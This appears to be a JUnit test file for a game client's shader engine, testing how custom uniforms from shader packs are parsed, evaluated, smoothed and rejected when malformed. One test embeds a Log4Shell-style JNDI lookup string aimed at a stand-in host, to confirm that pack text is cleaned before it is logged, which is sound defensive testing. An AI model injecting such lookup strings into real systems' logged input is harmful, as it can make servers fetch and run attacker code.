package me.hazch.pvpclient.shader.uniform;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.within;

import java.util.LinkedHashMap;
import java.util.Map;
import java.util.Set;
import me.hazch.pvpclient.shader.program.PackConstants;
import me.hazch.pvpclient.shader.uniform.UniformValue.OfFloat;
import me.hazch.pvpclient.shader.uniform.UniformValue.OfInt;
import me.hazch.pvpclient.shader.uniform.UniformValue.OfVec3;
import org.junit.jupiter.api.Test;

/** The uniforms a pack defines in shaders.properties. */
class CustomUniformsTest {

	private static final Set<String> BUILTINS = Set.of("frameCounter", "biome", "temperature", "rainStrength", "cameraPosition.y");

	/** The two Sildurs lines and the TAA one, as the pack writes them. */
	private static Map<String, String> sildurs() {
		Map<String, String> entries = new LinkedHashMap<>();
		entries.put("uniform.float.inSwamp", "smooth(1, if(in(biome, BIOME_SWAMP, BIOME_SWAMP_HILLS), 1, 0), 5)");
		entries.put("uniform.float.BiomeTemp", "temperature");
		entries.put("uniform.int.framemod8", "fmod(frameCounter, 8)");
		return entries;
	}

	private static Map<String, Double> builtins(double frame, double biome, double temperature) {
		return Map.of("frameCounter", frame, "biome", biome, "temperature", temperature, "rainStrength", 0.0, "cameraPosition.y", 64.0);
	}

	@Test
	void theUniformsOfSildursComeOutOfTheirExpressions() {
		CustomUniforms custom = CustomUniforms.parse(sildurs(), BUILTINS);

		Map<String, UniformValue> uniforms = custom.evaluate(builtins(13, 1, 0.8), 0.016F);

		assertThat(custom.problems()).isEmpty();
		assertThat(uniforms).containsEntry("framemod8", new OfInt(5)).containsEntry("BiomeTemp", new OfFloat(0.8F))
			.containsEntry("inSwamp", new OfFloat(0.0F));
	}

	@Test
	void theFrameCounterWrapsEveryEightFrames() {
		CustomUniforms custom = CustomUniforms.parse(sildurs(), BUILTINS);

		for (int frame = 0; frame < 20; frame++) {
			assertThat(custom.evaluate(builtins(frame, 1, 0.8), 0.016F)).containsEntry("framemod8", new OfInt(frame % 8));
		}
	}

	@Test
	void smoothStartsAtItsTargetThenClosesHalfTheDistanceEveryHalfLife() {
		CustomUniforms custom = CustomUniforms.parse(sildurs(), BUILTINS);

		assertThat(custom.evaluate(builtins(0, 6, 0.8), 0.016F)).containsEntry("inSwamp", new OfFloat(1.0F));
		float afterOneHalfLife = ((OfFloat) custom.evaluate(builtins(1, 1, 0.8), 5.0F).get("inSwamp")).value();
		float afterTwo = ((OfFloat) custom.evaluate(builtins(2, 1, 0.8), 5.0F).get("inSwamp")).value();

		assertThat(afterOneHalfLife).isCloseTo(0.5F, within(0.0001F));
		assertThat(afterTwo).isCloseTo(0.25F, within(0.0001F));
	}

	@Test
	void variablesAreNamesForTheEntriesBelowThemAndAreNotUniforms() {
		Map<String, String> entries = new LinkedHashMap<>();
		entries.put("variable.bool.cold", "temperature < 0.2");
		entries.put("uniform.float.coldNess", "if(cold, 1, 0.25)");

		Map<String, UniformValue> uniforms = CustomUniforms.parse(entries, BUILTINS).evaluate(builtins(0, 12, 0.0), 0.016F);

		assertThat(uniforms).containsOnlyKeys("coldNess").containsEntry("coldNess", new OfFloat(1.0F));
	}

	@Test
	void aBoolUniformIsZeroOrOne() {
		Map<String, String> entries = Map.of("uniform.bool.raining", "rainStrength > 0.5");

		CustomUniforms custom = CustomUniforms.parse(entries, BUILTINS);

		assertThat(custom.evaluate(Map.of("rainStrength", 0.9), 0.016F)).containsEntry("raining", new OfInt(1));
		assertThat(custom.evaluate(Map.of("rainStrength", 0.1), 0.016F)).containsEntry("raining", new OfInt(0));
	}

	@Test
	void anEntryThatCannotBeUsedIsLeftOutAndTheRestStillWork() {
		Map<String, String> entries = new LinkedHashMap<>();
		entries.put("uniform.float.broken", "nothingLikeThis + 1");
		entries.put("uniform.vec2.texelSize", "vec2(1.0 / viewWidth, 1.0 / viewHeight)");
		entries.put("uniform.float.frameCounter", "1");
		entries.put("uniform.float..", "1");
		entries.put("uniform.float.fine", "cameraPosition.y * 2");

		CustomUniforms custom = CustomUniforms.parse(entries, BUILTINS);
		Map<String, UniformValue> uniforms = custom.evaluate(builtins(0, 1, 0.8), 0.016F);

		assertThat(uniforms).containsOnlyKeys("fine").containsEntry("fine", new OfFloat(128.0F));
		assertThat(custom.problems()).hasSize(4).anyMatch(problem -> problem.contains("uniform.float.broken"))
			.anyMatch(problem -> problem.contains("vec2")).anyMatch(problem -> problem.contains("already"));
	}

	@Test
	void vectorUniformsAreMadeOfOneExpressionPerPartAndMayUseTheVariablesAboveThem() {
		Set<String> names = Set.of("viewWidth", "viewHeight", "sunPosition.x", "sunPosition.y", "sunPosition.z");
		Map<String, String> entries = new LinkedHashMap<>();
		entries.put("variable.float.sunL", "1 / sqrt(sunPosition.x*sunPosition.x + sunPosition.y*sunPosition.y + sunPosition.z*sunPosition.z)");
		entries.put("uniform.vec2.resolutionInv", "vec2(1.0/viewWidth, 1.0/viewHeight)");
		entries.put("uniform.vec3.sunPosN", "vec3(sunPosition.x*sunL, sunPosition.y*sunL, sunPosition.z*sunL)");
		entries.put("uniform.vec4.mixed", " vec4( min(1, 2) , max(viewWidth, 1), if(viewWidth > 1, 1, 0), 4 ) ");
		CustomUniforms custom = CustomUniforms.parse(entries, names);

		Map<String, UniformValue> uniforms = custom.evaluate(
			Map.of("viewWidth", 1000.0, "viewHeight", 500.0, "sunPosition.x", 0.0, "sunPosition.y", 0.0, "sunPosition.z", -50.0), 0.016F);

		assertThat(custom.problems()).isEmpty();
		assertThat(uniforms).containsOnlyKeys("resolutionInv", "sunPosN", "mixed")
			.containsEntry("resolutionInv", new UniformValue.OfVec2(0.001F, 0.002F))
			.containsEntry("sunPosN", new UniformValue.OfVec3(0.0F, 0.0F, -1.0F))
			.containsEntry("mixed", new UniformValue.OfVec4(1.0F, 1000.0F, 1.0F, 4.0F));
	}

	@Test
	void aVectorWithTheWrongShapeIsLeftOutWithAnExplanation() {
		Map<String, String> entries = new LinkedHashMap<>();
		entries.put("uniform.vec2.few", "vec2(1)");
		entries.put("uniform.vec3.many", "vec3(1, 2, 3, 4)");
		entries.put("uniform.vec2.other", "vec3(1, 2)");
		entries.put("uniform.vec2.trailing", "vec2(1, 2) + 1");
		entries.put("uniform.vec2.open", "vec2(1, 2");
		entries.put("uniform.vec2.plain", "1");
		entries.put("variable.vec2.notAUniform", "vec2(1, 2)");
		entries.put("uniform.vec2.fine", "vec2(1, (2 + 3))");

		CustomUniforms custom = CustomUniforms.parse(entries, Set.of());

		assertThat(custom.evaluate(Map.of(), 0.016F)).containsOnlyKeys("fine").containsEntry("fine", new UniformValue.OfVec2(1.0F, 5.0F));
		assertThat(custom.problems()).hasSize(7);
	}

	@Test
	void theSmoothingOfEachPartOfAVectorIsRememberedOnItsOwn() {
		Map<String, String> entries = Map.of("uniform.vec2.fading", "vec2(smooth(x, 1, 1), smooth(1 - x, 1, 1))");
		CustomUniforms custom = CustomUniforms.parse(entries, Set.of("x"));

		custom.evaluate(Map.of("x", 0.0), 0.016F);
		Map<String, UniformValue> later = custom.evaluate(Map.of("x", 1.0), 1.0F);

		assertThat(later.get("fading")).isEqualTo(new UniformValue.OfVec2(0.5F, 0.5F));
	}

	@Test
	void aPackWithNoneHasNothingToEvaluate() {
		CustomUniforms custom = CustomUniforms.parse(Map.of(), BUILTINS);

		assertThat(custom.isEmpty()).isTrue();
		assertThat(custom.problems()).isEmpty();
		assertThat(custom.evaluate(builtins(0, 1, 0.8), 0.016F)).isEmpty();
	}

	@Test
	void everyNameTheRendererOffersIsRealAndAgreesWithTheUniforms() {
		FrameClock clock = new FrameClock(12.0F, 0.016F, 77);
		float[] identity = MatrixMath.identity();
		FrameState frame = new FrameState(1280, 720, identity, identity, identity, identity, clock, 30_500L);

		Map<String, Double> scalars = Uniforms.scalars(frame);
		Map<String, UniformValue> uniforms = Uniforms.compute(frame);

		assertThat(scalars.keySet()).isEqualTo(Uniforms.scalarNames());
		assertThat(scalars.get("frameCounter")).isEqualTo(77.0);
		assertThat(scalars.get("worldTime")).isEqualTo(6500.0);
		assertThat(scalars.get("worldDay")).isEqualTo(1.0);
		assertThat(uniforms.get("viewWidth")).isEqualTo(new OfFloat(1280.0F));
		assertThat(uniforms.get("frameCounter")).isEqualTo(new OfInt(77));
		assertThat(uniforms.get("worldTime")).isEqualTo(new OfInt(6500));
		assertThat(uniforms.get("rainStrength")).isEqualTo(new OfFloat(0.0F));
	}

	@Test
	void thePartsOfTheSunTheExpressionsReadAreTheOnesTheProgramsGet() {
		FrameClock clock = new FrameClock(12.0F, 0.016F, 77);
		float[] view = MatrixMath.multiply(MatrixMath.rotationX(20.0F), MatrixMath.rotationY(130.0F));
		float[] identity = MatrixMath.identity();
		FrameState frame = new FrameState(1280, 720, identity, view, identity, identity, clock, 6_000L, Environment.NEUTRAL,
			PackConstants.defaults());

		Map<String, Double> scalars = Uniforms.scalars(frame);
		OfVec3 sun = (OfVec3) Uniforms.compute(frame).get("sunPosition");
		OfVec3 up = (OfVec3) Uniforms.compute(frame).get("upPosition");

		assertThat(scalars.get("sunPosition.x")).isEqualTo((double) sun.x());
		assertThat(scalars.get("sunPosition.y")).isEqualTo((double) sun.y());
		assertThat(scalars.get("sunPosition.z")).isEqualTo((double) sun.z());
		assertThat(scalars.get("upPosition.y")).isEqualTo((double) up.y());
		assertThat(scalars).containsKeys("moonPosition.x", "shadowLightPosition.z");
	}

	@Test
	void theElementsOfTheCameraMatricesAreNamesPacksCanUse() {
		float[] projection = MatrixMath.ortho(-2.0F, 2.0F, -1.0F, 1.0F, 0.1F, 100.0F);
		float[] identity = MatrixMath.identity();
		FrameState frame = new FrameState(1280, 720, projection, identity, identity, identity, FrameClock.START, 0L);
		Map<String, Double> scalars = Uniforms.scalars(frame);
		CustomUniforms custom = CustomUniforms.parse(Map.of("uniform.float.scale", "gbufferProjection.1.1 * 10 + gbufferModelView.0.0"),
			Uniforms.scalarNames());

		assertThat(custom.problems()).isEmpty();
		assertThat(scalars.get("gbufferProjection.1.1")).isEqualTo((double) projection[5]);
		assertThat(custom.evaluate(scalars, 0.016F).get("scale")).isEqualTo(new OfFloat((float) (projection[5] * 10 + 1.0)));
	}

	@Test
	void theCustomValuesReachTheProgramsThroughTheFrame() {
		float[] identity = MatrixMath.identity();
		FrameState frame = new FrameState(1, 1, identity, identity, identity, identity, FrameClock.START, 0L, Environment.NEUTRAL,
			PackConstants.defaults(), Map.of("framemod8", new OfInt(3)));

		assertThat(Uniforms.compute(frame)).containsEntry("framemod8", new OfInt(3));
	}

	@Test
	void textFromThePackIsCleanedBeforeItReachesTheProblemsAndSoTheLog() {
		Map<String, String> entries = new LinkedHashMap<>();
		entries.put("uniform.${jndi:ldap://evil/x}.name", "1");
		entries.put("uniform.float.na${me", "1");

		CustomUniforms custom = CustomUniforms.parse(entries, BUILTINS);

		assertThat(custom.problems()).hasSize(2).noneMatch(problem -> problem.contains("$"));
	}

	@Test
	void aPackCannotRedefineAUniformTheRendererGives() {
		Map<String, String> entries = new LinkedHashMap<>();
		entries.put("uniform.float.sunAngle", "0.5");
		entries.put("uniform.float.atlasSize", "1");
		entries.put("uniform.float.gbufferModelView", "1");

		CustomUniforms custom = CustomUniforms.parse(entries, BUILTINS);

		assertThat(custom.problems()).hasSize(3).allMatch(problem -> problem.contains("already"));
		assertThat(custom.evaluate(builtins(0, 1, 0.8), 0.016F)).isEmpty();
	}

	@Test
	void theAnglesOfTheSunAreNamesExpressionsCanRead() {
		FrameState frame = new FrameState(1, 1, MatrixMath.identity(), MatrixMath.identity(), MatrixMath.identity(), MatrixMath.identity(),
			FrameClock.START, 0L);

		assertThat(Uniforms.scalars(frame)).containsKeys("sunAngle", "shadowAngle");
	}

	@Test
	void aSmoothedValueNeverDependsOnANumberThatWasNotOne() {
		Map<String, String> entries = Map.of("uniform.float.fade", "smooth(1, sqrt(rainStrength - 1), 1)");
		CustomUniforms custom = CustomUniforms.parse(entries, BUILTINS);

		for (int frame = 0; frame < 3; frame++) {
			assertThat(((OfFloat) custom.evaluate(builtins(frame, 1, 0.8), 0.5F).get("fade")).value()).isFinite();
		}
	}
}
